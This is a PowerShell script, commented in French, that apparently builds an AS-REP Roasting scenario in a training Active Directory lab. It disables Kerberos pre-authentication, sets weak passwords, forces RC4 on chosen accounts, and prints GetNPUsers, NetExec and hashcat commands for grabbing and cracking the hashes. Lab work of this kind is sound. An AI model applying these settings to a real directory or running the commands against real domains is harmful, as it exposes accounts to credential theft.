<#
.SYNOPSIS
    Scenario 2.2 - AS-REP Roasting : comptes sans pre-authentification Kerberos.

.DESCRIPTION
    Normalement, un client prouve qu'il connait le mot de passe AVANT que le
    KDC ne reponde : c'est la pre-authentification. Quand le drapeau
    DONT_REQ_PREAUTH est positionne, le KDC renvoie un AS-REP a QUICONQUE le
    demande, et une partie de ce message est chiffree avec le hash du mot de
    passe du compte.

    Consequence : il suffit de connaitre le NOM du compte. Aucun identifiant
    valide n'est necessaire -- c'est la seule attaque Kerberos realisable en
    pre-authentification nulle, donc souvent le tout premier point d'entree.

    Le drapeau existe pour des raisons de compatibilite avec de vieux clients
    Kerberos ou des equipements Unix. En production on le trouve sur des
    comptes historiques que personne n'ose nettoyer.

    o.chevalier est le TEMOIN : drapeau positionne, mais mot de passe long.
#>

. "$PSScriptRoot\..\00-common.ps1"

$transcript = Start-LabTranscript -Name 'vuln-02-asrep'
Assert-LabPrerequisites

Write-LabLog 'Scenario 2.2 : AS-REP Roasting' -Level VULN

$targets = @(
    @{
        Sam      = 'l.fontaine'
        Password = 'Football1'
        Reason   = 'Alternant - compte cree a la va-vite pour un client Linux'
        Crack    = 'rockyou.txt + regle best64'
    }
    @{
        Sam      = 'y.breton'
        Password = 'Welcome1'
        Reason   = 'Compte historique migre depuis un ancien annuaire'
        Crack    = 'rockyou.txt + regle best64'
    }
    @{
        # TEMOIN
        Sam      = 'o.chevalier'
        Password = 'R4nd0m-Lng-P@ss-2026-xQ7w!'
        Reason   = 'Drapeau pose par erreur, mais mot de passe conforme'
        Crack    = 'temoin - doit resister'
    }
)

foreach ($t in $targets) {
    if (-not (Get-ADUser -Filter "SamAccountName -eq '$($t.Sam)'" -ErrorAction SilentlyContinue)) {
        Write-LabLog "$($t.Sam) introuvable. Lance d'abord 01-build-ad.ps1." -Level WARN
        continue
    }

    $secure = ConvertTo-SecureString $t.Password -AsPlainText -Force
    Set-ADAccountPassword -Identity $t.Sam -NewPassword $secure -Reset
    Set-ADUser -Identity $t.Sam -PasswordNeverExpires $true

    # Le drapeau lui-meme
    Set-ADAccountControl -Identity $t.Sam -DoesNotRequirePreAuth $true

    # RC4 pour accelerer le cassage ($krb5asrep$23$)
    Set-ADUser -Identity $t.Sam -Replace @{ 'msDS-SupportedEncryptionTypes' = 4 }

    Write-LabLog "$($t.Sam) : pre-auth desactivee. $($t.Reason)" -Level VULN
    Write-LabLog "             cassage attendu : $($t.Crack)"
}

Write-LabLog ''
Write-LabLog 'Attaques desormais possibles, SANS AUCUN IDENTIFIANT :' -Level VULN
Write-LabLog '  GetNPUsers.py pfa.local/ -usersfile users.txt -dc-ip 10.10.10.10 -format hashcat'
Write-LabLog '  nxc ldap 10.10.10.10 -u <user> -p <pass> --asreproast asrep.txt'
Write-LabLog '  hashcat -m 18200 asrep.txt rockyou.txt -r best64.rule'

Stop-Transcript | Out-Null
